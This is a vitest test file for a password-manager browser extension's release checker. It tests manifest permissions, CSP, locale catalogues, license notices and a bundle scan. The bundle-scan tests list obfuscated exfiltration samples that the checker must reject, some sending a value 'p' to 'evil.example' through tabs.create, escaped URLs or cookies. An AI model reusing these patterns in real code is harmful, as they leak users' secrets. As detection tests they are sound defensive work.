import { spawnSync } from 'node:child_process';
import { readFileSync } from 'node:fs';
import { mkdir, mkdtemp, rm, writeFile } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { pathToFileURL } from 'node:url';

import { afterEach, beforeAll, describe, expect, it } from 'vitest';

import { looksGermanInEnglish } from './german-text';

const CHECK_EXTENSION = path.resolve('scripts/check-extension.mjs');

type Catalogue = Record<string, { message: string; description?: string; placeholders?: object }>;
type Manifest = Record<string, unknown>;

interface CheckExtension {
  EXTENSION_TEST_MARKER: string;
  EXTENSION_TEST_HOSTS: string[];
  EXTENSION_TEST_HOST_NAME: string;
  manifestProblems(manifest: Manifest, variant?: string): string[];
  localeProblems(catalogues: Record<string, Catalogue>, manifestText?: string): string[];
  codeProblems(files: Record<string, string>, variant?: string): string[];
  testMarkerProblems(files: Record<string, string>): string[];
  missingNotices(packages: Array<{ name: string; version: string }>, notices: string): string[];
}

let check: CheckExtension;

beforeAll(async () => {
  check = (await import(pathToFileURL(CHECK_EXTENSION).href)) as CheckExtension;
});

function source<T>(file: string): T {
  return JSON.parse(readFileSync(path.join('extension', file), 'utf8')) as T;
}

/** The manifest as vite.extension.config.ts writes it for the store. */
function releaseManifest(): Manifest {
  return { ...source<Manifest>('manifest.json'), version: '2.0.0' };
}

function catalogues(): { de: Catalogue; en: Catalogue } {
  return {
    de: source<Catalogue>('_locales/de/messages.json'),
    en: source<Catalogue>('_locales/en/messages.json'),
  };
}

const directories: string[] = [];

afterEach(async () => {
  await Promise.all(directories.splice(0).map((dir) => rm(dir, { recursive: true, force: true })));
});

describe('extension/manifest.json', () => {
  it('besteht die Prüfung: nur nativeMessaging, activeTab, scripting, leere Listen, strenge CSP', () => {
    const manifest = releaseManifest();
    expect(check.manifestProblems(manifest)).toEqual([]);
    expect(manifest.permissions).toEqual(['nativeMessaging', 'activeTab', 'scripting']);
    expect(manifest.externally_connectable).toEqual({ ids: [], matches: [] });
    expect(manifest.content_security_policy).toEqual({
      extension_pages:
        "default-src 'self'; connect-src 'none'; object-src 'none'; form-action 'none'; " +
        "base-uri 'none'",
    });
    for (const key of [
      'host_permissions',
      'optional_permissions',
      'optional_host_permissions',
      'content_scripts',
      'web_accessible_resources',
      'key',
      'update_url',
    ]) {
      expect(manifest).not.toHaveProperty(key);
    }
  });

  it.each([
    ['storage', { permissions: ['nativeMessaging', 'activeTab', 'scripting', 'storage'] }],
    ['tabs', { permissions: ['nativeMessaging', 'activeTab', 'scripting', 'tabs'] }],
    ['host_permissions', { host_permissions: ['https://*/*'] }],
    ['content_scripts', { content_scripts: [{ matches: ['<all_urls>'], js: ['a.js'] }] }],
    ['web_accessible_resources', { web_accessible_resources: [] }],
    ['key', { key: 'MIIB' }],
    ['optional_permissions', { optional_permissions: ['storage'] }],
    ['externally_connectable', { externally_connectable: { ids: ['*'], matches: [] } }],
    ['externally_connectable matches', { externally_connectable: { matches: [] } }],
    ['CSP', { content_security_policy: { extension_pages: "default-src 'self'" } }],
    [
      'CSP ohne form-action und base-uri',
      {
        content_security_policy: {
          extension_pages: "default-src 'self'; connect-src 'none'; object-src 'none'",
        },
      },
    ],
    [
      'CSP sandbox',
      {
        content_security_policy: {
          extension_pages: "default-src 'self'; connect-src 'none'; object-src 'none'",
          sandbox: "sandbox allow-scripts; script-src 'self' 'unsafe-eval'",
        },
      },
    ],
    ['Testmarkierung', { version_name: '2.0.0 KRYPTRIS_EXTENSION_TEST_BUILD_DO_NOT_SHIP' }],
    ['Tastenkürzel', { commands: { 'fill-login': { suggested_key: { default: 'Ctrl+L' } } } }],
    ['Manifest V2', { manifest_version: 2 }],
  ])('lehnt %s im Release-Manifest ab', (_label, change) => {
    expect(check.manifestProblems({ ...releaseManifest(), ...change })).not.toEqual([]);
  });

  it('verlangt in der Testvariante die Markierung und genau die Testdomain', () => {
    const test = {
      ...releaseManifest(),
      version_name: `2.0.0 ${check.EXTENSION_TEST_MARKER}`,
      host_permissions: check.EXTENSION_TEST_HOSTS,
    };
    expect(check.manifestProblems(test, 'test')).toEqual([]);
    expect(check.manifestProblems({ ...test, version_name: '2.0.0' }, 'test')).not.toEqual([]);
    expect(
      check.manifestProblems({ ...test, host_permissions: ['<all_urls>'] }, 'test'),
    ).not.toEqual([]);
    expect(check.manifestProblems(test, 'release')).not.toEqual([]);
  });
});

describe('extension/_locales', () => {
  it('hat Deutsch und Englisch mit denselben Schlüsseln, Platzhaltern und Markierungen', () => {
    const { de, en } = catalogues();
    const manifestText = readFileSync('extension/manifest.json', 'utf8');
    expect(check.localeProblems({ de, en }, manifestText)).toEqual([]);
    expect(Object.keys(en)).toEqual(Object.keys(de));
    for (const key of Object.keys(de)) {
      expect(Object.keys(en[key]?.placeholders ?? {}), key).toEqual(
        Object.keys(de[key]?.placeholders ?? {}),
      );
      expect(en[key]?.message.match(/\$[A-Z]+\$/gu) ?? [], key).toEqual(
        de[key]?.message.match(/\$[A-Z]+\$/gu) ?? [],
      );
    }
    expect(de.htmlLang?.message).toBe('de');
    expect(en.htmlLang?.message).toBe('en');
  });

  it('übernimmt die Texte aus dem Plan wörtlich und schreibt Englisch ohne Deutsch', () => {
    const { de, en } = catalogues();
    expect(de.pairCodePrompt?.message).toBe('Code aus Kryptris eingeben');
    expect(de.locked?.message).toBe(
      'Kryptris ist gesperrt oder läuft nicht. Bitte Kryptris öffnen und entsperren.',
    );
    expect(de.hostMissing?.message).toBe(
      'Kryptris-Programm nicht gefunden. Bitte Browser-Anbindung in Kryptris einschalten.',
    );
    expect(de.noEntries?.message).toBe('Keine Einträge für $HOST$.');
    expect(de.fill?.message).toBe('Ausfüllen');
    expect(de.httpHint?.message).toBe('Diese Seite verwendet kein HTTPS.');
    for (const [key, entry] of Object.entries(en)) {
      expect(looksGermanInEnglish(entry.message), `${key}: ${entry.message}`).toBe(false);
    }
  });

  it('erkennt fehlende Schlüssel, abweichende Platzhalter und einseitige Markierungen', () => {
    const base = catalogues();
    const without = { ...base, en: { ...base.en } };
    delete without.en.fill;
    expect(check.localeProblems(without)).not.toEqual([]);
    const placeholder = {
      ...base,
      en: { ...base.en, noEntries: { message: 'No entries.' } },
    };
    expect(check.localeProblems(placeholder)).not.toEqual([]);
    const unmarked = {
      ...base,
      en: { ...base.en, locked: { message: 'Kryptris is locked.', description: 'x' } },
    };
    expect(check.localeProblems(unmarked)).not.toEqual([]);
    expect(check.localeProblems({ de: base.de })).not.toEqual([]);
    expect(check.localeProblems(base, '"name": "__MSG_missing__"')).not.toEqual([]);
  });
});

describe('Bundle-Scan', () => {
  it.each([
    ['fetch', 'await fetch(u)'],
    ['XMLHttpRequest', 'new XMLHttpRequest()'],
    ['WebSocket', 'new WebSocket(u)'],
    ['EventSource', 'new EventSource(u)'],
    ['sendBeacon', 'navigator.sendBeacon(u, b)'],
    ['importScripts', 'importScripts("x.js")'],
    ['onMessageExternal', 'chrome.runtime.onMessageExternal.addListener(f)'],
    ['onConnectExternal', 'chrome.runtime.onConnectExternal.addListener(f)'],
    ['chrome.storage', 'chrome.storage.local.set(v)'],
    ['localStorage', 'localStorage.setItem(k, v)'],
    ['http-Adresse', 'const u = "http://example.com/x"'],
    ['https-Adresse', 'const u = `https://example.com/${x}`'],
    // Other ways out of a page or the extension, each found in a review.
    ['fetch über globalThis[…]', 'globalThis["fe"+"tch"](u)'],
    ['chrome[…]', 'chrome["storage"].local.set({p})'],
    ['chrome als Alias', 'const c=chrome;c.storage.local.set({p})'],
    ['new Image', 'new Image().src=u'],
    ['protokollrelative Adresse', 'x.src="//evil.example/a"'],
    ['maskierte Adresse', 'u="https:\\/\\/evil.example/"'],
    ['maskiertes Schema', 'u="\\u0068ttps://evil.example"'],
    ['import()', 'import("data:text/javascript,1")'],
    ['tabs.create mit Website', 'chrome.tabs.create({url:"ht"+"tps://evil.example/?"+p})'],
    ['tabs.update', 'chrome.tabs.update(id,{url:u})'],
    ['window.open', 'window.open(u)'],
    ['location.href', 'location.href=u'],
    ['location =', 'location = u'],
    ['location.assign', 'location.assign(u)'],
    ['submit()', 'f.submit()'],
    ['requestSubmit()', 'f.requestSubmit()'],
    ['click()', 'b.click()'],
    ['runtime.onMessage', 'chrome.runtime.onMessage.addListener(h)'],
    ['runtime.onConnect', 'chrome.runtime.onConnect.addListener(h)'],
    ['sendMessage', 'chrome.runtime.sendMessage("id",m)'],
    ['webkitRTCPeerConnection', 'new webkitRTCPeerConnection({})'],
    ['Worker', 'new Worker(u)'],
    ['serviceWorker', 'navigator.serviceWorker.register(u)'],
    ['prefetch', 'l.rel="prefetch";l.href=u'],
    ['document.cookie', 'document.cookie="p="+p'],
    ['caches', 'caches.open("x")'],
    ['chrome.downloads', 'chrome.downloads.download({url:u})'],
  ])('lehnt %s ab', (_label, code) => {
    expect(check.codeProblems({ 'assets/a.js': code })).not.toEqual([]);
  });

  it('erlaubt genau die chrome-Aufrufe der Erweiterung und tabs.create nur für den Kopplungs-Tab', () => {
    expect(
      check.codeProblems({
        'assets/a.js':
          'chrome.runtime.connectNative(`h`);chrome.runtime.lastError?.message;' +
          'chrome.scripting.executeScript(i);chrome.tabs.get(1);chrome.tabs.query(q);' +
          'chrome.i18n.getMessage(k,s);chrome.action.openPopup();' +
          'chrome.commands.onCommand.addListener(f);port.onMessage.addListener(g);' +
          'chrome.tabs.create({url:chrome.runtime.getURL(`popup.html#pair`)}).then(f)',
      }),
    ).toEqual([]);
    expect(
      check.codeProblems({
        'assets/a.js':
          'chrome.tabs.create({url:chrome.runtime.getURL(`popup.html#pair`)});chrome.tabs.create(o)',
      }),
    ).not.toEqual([]);
  });

  it('erlaubt die Origin-Schreibweise des Abgleichs und die Schema-Kennungen von zod', () => {
    expect(
      check.codeProblems({
        'assets/a.js':
          'return{origin:`https://${o}`};x=`http://[${e}]`;' +
          's="https://json-schema.org/draft/2020-12/schema";t="http://json-schema.org/draft-07/schema#"',
      }),
    ).toEqual([]);
  });

  it('lehnt Testcode und die Testmarkierung nur im Release ab', () => {
    const files = {
      'sw.js': 'globalThis.kryptrisShortcut=f',
      'assets/popup.js': 'new URLSearchParams(location.search)',
      'manifest.json': `{"version_name":"${check.EXTENSION_TEST_MARKER}"}`,
    };
    expect(check.codeProblems(files, 'release')).toHaveLength(4);
    expect(check.codeProblems(files, 'test')).toEqual([]);
    const host = { 'assets/actions.js': `connectNative(\`${check.EXTENSION_TEST_HOST_NAME}\`)` };
    expect(check.EXTENSION_TEST_HOST_NAME).toBe('org.kryptris.browser.e2e');
    expect(check.codeProblems(host, 'release')).toHaveLength(1);
    expect(check.codeProblems(host, 'test')).toEqual([]);
  });

  it('verlangt die Markierung im sw.js und im Popup-Skript der Testvariante', () => {
    const marked = `globalThis.kryptrisTestBuild="${check.EXTENSION_TEST_MARKER}"`;
    const html = '<script type="module" crossorigin src="./assets/popup-1.js"></script>';
    expect(
      check.testMarkerProblems({
        'popup.html': html,
        'sw.js': marked,
        'assets/popup-1.js': marked,
      }),
    ).toEqual([]);
    expect(
      check.testMarkerProblems({ 'popup.html': html, 'sw.js': marked, 'assets/popup-1.js': '' }),
    ).toHaveLength(1);
    expect(
      check.testMarkerProblems({ 'popup.html': html, 'sw.js': '', 'assets/popup-1.js': marked }),
    ).toHaveLength(1);
    expect(check.testMarkerProblems({ 'sw.js': marked })).toHaveLength(1);
  });

  it('lehnt Inline-Skripte und Inline-Ereignisse in HTML ab', () => {
    expect(check.codeProblems({ 'popup.html': '<script>alert(1)</script>' })).not.toEqual([]);
    expect(check.codeProblems({ 'popup.html': '<button onclick="x()">' })).not.toEqual([]);
    expect(
      check.codeProblems({ 'popup.html': '<script type="module" src="./a.js"></script>' }),
    ).toEqual([]);
  });

  it('prüft einen Ordner: unerwartete Dateien und Quelltextkarten fallen auf', async () => {
    const root = await mkdtemp(path.join(os.tmpdir(), 'kryptris-extension-'));
    directories.push(root);
    await mkdir(path.join(root, 'assets'), { recursive: true });
    for (const language of ['de', 'en']) {
      await mkdir(path.join(root, '_locales', language), { recursive: true });
      await writeFile(
        path.join(root, '_locales', language, 'messages.json'),
        readFileSync(`extension/_locales/${language}/messages.json`),
      );
    }
    await writeFile(path.join(root, 'manifest.json'), JSON.stringify(releaseManifest()));
    await writeFile(path.join(root, 'popup.html'), '<script type="module" src="./a.js"></script>');
    await writeFile(path.join(root, 'sw.js'), 'chrome.runtime.connectNative(h)');
    await writeFile(path.join(root, 'assets', 'popup-1.js'), 'void 0');

    const missing = spawnSync(process.execPath, [CHECK_EXTENSION, root], { encoding: 'utf8' });
    expect(missing.status).toBe(1);
    expect(missing.stderr).toContain('LICENSE.txt fehlt');
    expect(missing.stderr).toContain('THIRD_PARTY_NOTICES.txt fehlt');
    await writeFile(path.join(root, 'LICENSE.txt'), readFileSync('LICENSE'));
    await writeFile(path.join(root, 'THIRD_PARTY_NOTICES.txt'), 'veraltet\n');
    const stale = spawnSync(process.execPath, [CHECK_EXTENSION, root], { encoding: 'utf8' });
    expect(stale.status).toBe(1);
    expect(stale.stderr).toContain('THIRD_PARTY_NOTICES.txt weicht von');
    await writeFile(
      path.join(root, 'THIRD_PARTY_NOTICES.txt'),
      readFileSync('THIRD_PARTY_NOTICES.txt'),
    );

    const ok = spawnSync(process.execPath, [CHECK_EXTENSION, root], { encoding: 'utf8' });
    expect(ok.stderr).toBe('');
    expect(ok.status).toBe(0);

    await writeFile(path.join(root, 'assets', 'popup-1.js.map'), '{}');
    const map = spawnSync(process.execPath, [CHECK_EXTENSION, root], { encoding: 'utf8' });
    expect(map.status).toBe(1);
    expect(map.stderr).toContain('popup-1.js.map');

    const test = spawnSync(process.execPath, [CHECK_EXTENSION, '--variant=test', root], {
      encoding: 'utf8',
    });
    expect(test.status).toBe(1);
  });

  it('findet gebündelte Pakete ohne eigenen Abschnitt in THIRD_PARTY_NOTICES.txt', () => {
    const notices = readFileSync('THIRD_PARTY_NOTICES.txt', 'utf8');
    const { version } = JSON.parse(readFileSync('node_modules/zod/package.json', 'utf8')) as {
      version: string;
    };
    expect(check.missingNotices([{ name: 'zod', version }], notices)).toEqual([]);
    // The overview line ("zod@<v>   MIT") is no section of its own.
    expect(check.missingNotices([{ name: 'zod', version }], `zod@${version}   MIT\n`)).toEqual([
      `zod@${version}`,
    ]);
    expect(check.missingNotices([{ name: 'zod', version: '0.0.1' }], notices)).toEqual([
      'zod@0.0.1',
    ]);
  });
});
